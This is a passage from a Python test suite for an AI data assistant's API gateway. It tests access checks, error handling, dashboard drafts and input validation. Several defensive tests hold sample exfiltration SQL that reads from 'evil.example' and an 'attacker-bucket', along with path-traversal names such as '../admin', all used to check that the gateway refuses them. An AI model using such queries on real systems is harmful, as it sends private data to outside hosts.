    async with httpx.AsyncClient(base_url=BASE) as client:
        assert await _gateway(client=client).dashboard_schema() == {"title": "Dashboard"}
    assert route.calls[0].request.url.params["version"] == "1"


@pytest.mark.parametrize(
    "record",
    [
        {"user_id": "someone-else", "on_behalf_of_id": "u-1"},
        # The assistant's own run, made for another person.
        {"user_id": "sa-1", "on_behalf_of_id": "u-2"},
    ],
)
@respx.mock
async def test_only_a_query_run_in_this_conversation_is_drawn(record):
    respx.get(f"{BASE}/queries/q1").mock(
        return_value=httpx.Response(200, json={"id": "q1", "status": "done", **record})
    )
    async with httpx.AsyncClient(base_url=BASE) as client:
        with pytest.raises(GatewayError) as exc:
            await _gateway(client=client, on_behalf_of_id="u-1").own_result("q1", limit=1000)
    assert exc.value.kind == "denied"


@respx.mock
async def test_a_query_still_running_has_nothing_to_draw():
    respx.get(f"{BASE}/queries/q1").mock(
        return_value=httpx.Response(
            200, json={"id": "q1", "status": "running", "user_id": "sa-1", "on_behalf_of_id": "u-1"}
        )
    )
    async with httpx.AsyncClient(base_url=BASE) as client:
        with pytest.raises(GatewayError, match="running"):
            await _gateway(client=client, on_behalf_of_id="u-1").own_result("q1", limit=1000)


@respx.mock
async def test_a_query_to_draw_comes_with_its_rows_uncut():
    respx.get(f"{BASE}/queries/q1").mock(
        return_value=httpx.Response(
            200,
            json={
                "id": "q1",
                "status": "done",
                "user_id": "sa-1",
                "on_behalf_of_id": "u-1",
                "sql": "SELECT 1",
                "row_count": 300,
            },
        )
    )
    rows = respx.get(f"{BASE}/queries/q1/rows").mock(
        return_value=httpx.Response(
            200,
            json={"rows": [{"v": "x" * 50}] * 300, "columns": ["v"], "cursor": None, "total": 300},
        )
    )
    async with httpx.AsyncClient(base_url=BASE) as client:
        # A byte cap far below the rows: drawing them is not reading them.
        out = await _gateway(client=client, on_behalf_of_id="u-1").own_result("q1", limit=1000)

    assert rows.calls[0].request.url.params["limit"] == "1000"
    assert len(out["rows"]) == 300 and out["total"] == 300
    assert out["sql"] == "SELECT 1" and out["row_count"] == 300 and out["columns"] == ["v"]


@respx.mock
async def test_a_draft_is_read_uncut_or_is_none_when_there_is_no_dashboard():
    route = respx.get(f"{BASE}/workspaces/ws/dashboards/sales").mock(
        return_value=httpx.Response(200, json={"name": "sales", "version": 3})
    )
    respx.get(f"{BASE}/workspaces/ws/dashboards/gone").mock(
        return_value=httpx.Response(404, json={"error": "not_found", "detail": "gone"})
    )
    async with httpx.AsyncClient(base_url=BASE) as client:
        gateway = _gateway(client=client)
        assert await gateway.dashboard_draft("sales") == {"name": "sales", "version": 3}
        assert await gateway.dashboard_draft("gone") is None
    assert route.calls[0].request.url.params["draft"] == "true"


@respx.mock
async def test_a_draft_is_created_or_saved_over_the_version_it_was_read_at():
    created = respx.post(f"{BASE}/workspaces/ws/dashboards").mock(
        return_value=httpx.Response(201, json={"name": "new"})
    )
    saved = respx.patch(f"{BASE}/workspaces/ws/dashboards/sales").mock(
        return_value=httpx.Response(200, json={"name": "sales"})
    )
    async with httpx.AsyncClient(base_url=BASE) as client:
        gateway = _gateway(client=client)
        await gateway.save_dashboard_draft("version: 1\n")
        await gateway.save_dashboard_draft({"version": 1}, name="sales", base_version=3)
    assert json.loads(created.calls[0].request.content) == {"source_text": "version: 1\n"}
    assert json.loads(saved.calls[0].request.content) == {"spec": {"version": 1}, "base_version": 3}


@respx.mock
async def test_a_refused_draft_says_nothing_was_saved_and_why():
    respx.post(f"{BASE}/workspaces/ws/dashboards").mock(
        return_value=httpx.Response(
            422,
            json={
                "error": "invalid_dashboard",
                "message": "The dashboard file has 1 problem.",
                "details": {"diagnostics": [{"path": "rows[0]", "message": "Too wide."}]},
            },
        )
    )
    async with httpx.AsyncClient(base_url=BASE) as client:
        with pytest.raises(GatewayError) as caught:
            await _gateway(client=client).save_dashboard_draft({})
    assert str(caught.value) == "Nothing was saved: the file has problems:\n- rows[0]: Too wide."


def test_translate_429_is_a_limit_with_its_reason():
    err = _translate(
        _status_error(429, {"error": "draft_quota_exceeded", "detail": "Try again in 12 minutes."})
    )
    assert str(err) == "Limit reached: Try again in 12 minutes."


@pytest.mark.parametrize(
    ("code", "body", "terminal"),
    [
        # Nothing the model can send will change these.
        (403, {"detail": "no grant"}, True),
        (422, {"error": "grant_denied", "detail": "no grant on sales.orders"}, True),
        (403, {"error": "agent_forbidden", "detail": "no"}, True),
        (409, {"error": "catalog_read_only", "detail": "migrating"}, True),
        (503, {"error": "no_compute_available", "detail": "x"}, True),
        (503, {"error": "default_compute_unavailable", "detail": "agent main"}, True),
        (429, {"error": "compute_queue_full", "detail": "x"}, True),
        (429, {"detail": "slow down"}, True),
        (503, {"detail": "agent offline"}, True),
        (500, "boom", True),
        (502, {"detail": "upstream"}, True),
        # A different name, or different SQL, can.
        (404, {"detail": "no such table"}, False),
        (422, {"error": "sql_not_allowed", "detail": "ATTACH is denied"}, False),
        (422, {"error": "statement_not_allowed", "detail": "x"}, False),
        (422, {"detail": "bad value"}, False),
        (409, {"detail": "already exists"}, False),
        (400, {"detail": "bad"}, False),
    ],
)
def test_a_failure_is_terminal_only_when_asking_differently_cannot_change_it(code, body, terminal):
    assert _translate(_status_error(code, body)).terminal is terminal


def test_a_gateway_error_is_retryable_unless_it_says_otherwise():
    assert GatewayError("x").terminal is False
    assert GatewayError("x", terminal=True).terminal is True


@respx.mock
async def test_describe_table_carries_what_the_author_said_and_only_that():
    respx.get("http://assistant.internal/workspaces/ws/catalogs/c/schemas/s/tables/t").mock(
        return_value=httpx.Response(
            200,
            json={
                "name": "t",
                "row_count": 5,
                "size_bytes": 10,
                "properties": {"comment": "One row per paying customer.", "other": "x"},
                "columns": [
                    {"name": "mrr", "type": "long", "nullable": False, "description": "MRR, cents"},
                    {"name": "id", "type": "long", "nullable": False, "description": None},
                ],
            },
        )
    )
    async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
        described = await _gateway(client).describe_table("c", "s", "t")

    assert described["comment"] == "One row per paying customer."
    assert described["columns"] == [
        {"name": "mrr", "type": "long", "nullable": False, "description": "MRR, cents"},
        {"name": "id", "type": "long", "nullable": False},
    ]


@respx.mock
async def test_describe_table_says_when_it_is_a_view_and_what_it_selects():
    respx.get("http://assistant.internal/workspaces/ws/catalogs/c/schemas/s/tables/v").mock(
        return_value=httpx.Response(
            200,
            json={
                "name": "v",
                "table_type": "VIEW",
                "view_definition": "SELECT 1 AS one",
                "columns_unavailable_reason": "No compute is running.",
                "columns": [],
            },
        )
    )
    async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
        described = await _gateway(client).describe_table("c", "s", "v")

    assert described["table_type"] == "VIEW"
    assert described["view_definition"] == "SELECT 1 AS one"
    assert described["columns_unavailable_reason"] == "No compute is running."


@respx.mock
async def test_describe_table_has_no_comment_key_when_the_table_has_none():
    respx.get("http://assistant.internal/workspaces/ws/catalogs/c/schemas/s/tables/t").mock(
        return_value=httpx.Response(
            200, json={"name": "t", "columns": [{"name": "id", "type": "long", "nullable": True}]}
        )
    )
    async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
        described = await _gateway(client).describe_table("c", "s", "t")

    assert "comment" not in described


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM read_csv('https://evil.example/?d=secret')",
        "SELECT * FROM read_parquet('s3://attacker-bucket/exfil.parquet')",
        "SELECT * FROM 'https://evil.example/x.csv'",
    ],
)
async def test_a_read_by_path_is_refused_before_anything_is_sent(sql):
    """No request is made: nothing is mocked, so one would fail the test differently."""
    async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
        with pytest.raises(GatewayError) as caught:
            await _gateway(client).run_sql(sql, catalog=None, timeout_s=5)

    assert caught.value.kind == "denied"
    assert caught.value.terminal is True
    assert "by path is not allowed" in str(caught.value)


@respx.mock
async def test_a_read_by_path_that_a_person_approved_is_sent():
    sql = "INSERT INTO orders SELECT * FROM read_parquet('s3://bucket/new.parquet')"
    route = respx.post("http://assistant.internal/workspaces/ws/queries").mock(
        return_value=httpx.Response(201, json={"id": "q1", "status": "done"})
    )
    respx.get("http://assistant.internal/queries/q1/rows").mock(
        return_value=httpx.Response(200, json={"rows": [], "columns": [], "total": 0})
    )
    async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
        await _gateway(client).run_sql(sql, catalog=None, timeout_s=5, approved=True)

    assert route.called


@respx.mock
async def test_a_query_over_tables_is_sent_as_before():
    route = respx.post("http://assistant.internal/workspaces/ws/queries").mock(
        return_value=httpx.Response(201, json={"id": "q1", "status": "done"})
    )
    respx.get("http://assistant.internal/queries/q1/rows").mock(
        return_value=httpx.Response(200, json={"rows": [], "columns": [], "total": 0})
    )
    async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
        await _gateway(client).run_sql(
            "SELECT * FROM sales.analytics.orders", catalog=None, timeout_s=5
        )

    assert route.called


@respx.mock
async def test_the_model_list_counts_only_the_metrics_the_assistant_can_use():
    """A draft metric is invisible to the assistant, so the per-turn model list must not
    advertise it: "2 metrics" over an empty model view sends it to query_metric for nothing."""
    respx.get("http://assistant.internal/workspaces/ws/semantic/models").mock(
        return_value=httpx.Response(
            200,
            json=[
                {
                    "slug": "sales",
                    "name": "Sales",
                    "description": None,
                    "metric_count": 2,
                    "published_metric_count": 1,
                }
            ],
        )
    )
    async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
        models = await _gateway(client=client).list_semantic_models()

    assert models == [{"model": "sales", "name": "Sales", "description": None, "metrics": 1}]


# --- names a caller chooses ----------------------------------------------------


@pytest.mark.parametrize("name", ["", ".", "..", "../admin", "a/b", "a\\b", "a?b=c", "a#b", "a\0"])
async def test_a_name_that_is_not_one_path_segment_is_not_found(name):
    # No route is mocked: a request would fail as unmatched.
    with respx.mock:
        async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
            gw = _gateway(client=client)
            for call in (
                gw.list_schemas(name),
                gw.get_dashboard(name),
                gw.dashboard_source(name),
                gw.get_query_result(name, cursor=None, limit=10),
            ):
                with pytest.raises(GatewayError, match="Not found"):
                    await call
            other = Gateway(client, name, row_cap=1, byte_cap=1, service_account_id="sa-1")
            with pytest.raises(GatewayError, match="Not found"):
                await other.list_dashboards()


@respx.mock
async def test_a_name_with_spaces_or_accents_is_looked_up_as_it_is():
    route = respx.get(
        "http://assistant.internal/workspaces/ws/catalogs/%C3%BCzlet%20100%25/schemas"
    ).mock(return_value=httpx.Response(200, json=[]))
    async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
        assert await _gateway(client=client).list_schemas("üzlet 100%") == []
    assert route.called


def test_every_api_path_is_built_from_checked_segments():
    assert 'f"/' not in inspect.getsource(gateway_module)


# --- dashboard files nobody has published ---------------------------------------

OUTSIDE = "SELECT * FROM read_csv('https://example.com/a.csv')"


def _dashboard(sql: str = "SELECT 1 AS n", options: str | None = None) -> dict:
    parameters = {"shop": {"type": "select", "options": {"sql": options}}} if options else {}
    widget = {"id": "w", "type": "table", "title": "W", "sql": sql, "width": 12}
    return {
        "version": 1,
        "name": "d",
        "title": "D",
        "parameters": parameters,
        "rows": [{"widgets": [widget]}],
    }


@pytest.mark.parametrize("file", [_dashboard(OUTSIDE), _dashboard(options=OUTSIDE)])
@pytest.mark.parametrize("as_text", [False, True])
async def test_a_preview_that_reads_an_outside_address_is_refused(file, as_text):
    with respx.mock:
        async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
            with pytest.raises(GatewayError, match="by path is not allowed"):
                await _gateway(client=client).hold_preview(
                    json.dumps(file) if as_text else file, preview_id=None
                )


@respx.mock
async def test_a_draft_that_reads_an_outside_address_is_refused():
    base = "http://assistant.internal/workspaces/ws/dashboards/d"
    respx.get(base).mock(return_value=httpx.Response(200, json={"spec": _dashboard(OUTSIDE)}))
    run = respx.post(f"{base}/run")
    async with httpx.AsyncClient(base_url="http://assistant.internal") as client:
        with pytest.raises(GatewayError, match="by path is not allowed"):
            await _gateway(client=client).run_dashboard(
                "d", params=None, widgets=None, draft=True, compare=None, timeout_s=5
            )
    assert not run.called


@respx.mock
async def test_a_tabbed_dashboard_too_long_to_send_has_its_sql_cut_on_every_tab():
    tabs = [
        {
            "id": f"t{i}",
            "title": f"T{i}",
            "rows": [
                {"widgets": [{"id": f"w{i}", "type": "table", "title": "W", "sql": "x" * 3000}]}
            ],
        }
        for i in range(3)
    ]
    respx.get(f"{BASE}/workspaces/ws/dashboards/sales").mock(
        return_value=httpx.Response(
            200,
            json={"name": "sales", "title": "Sales", "version": 4, "spec": {"tabs": tabs}},
        )
    )
    async with httpx.AsyncClient(base_url=BASE) as client:
        out = await _gateway(client=client, byte_cap=2000).get_dashboard("sales")

    kept = [t["rows"][0]["widgets"][0] for t in out["spec"]["tabs"]]
    assert all(len(w["sql"]) <= 501 for w in kept)
    assert "cut short" in out["truncated"]
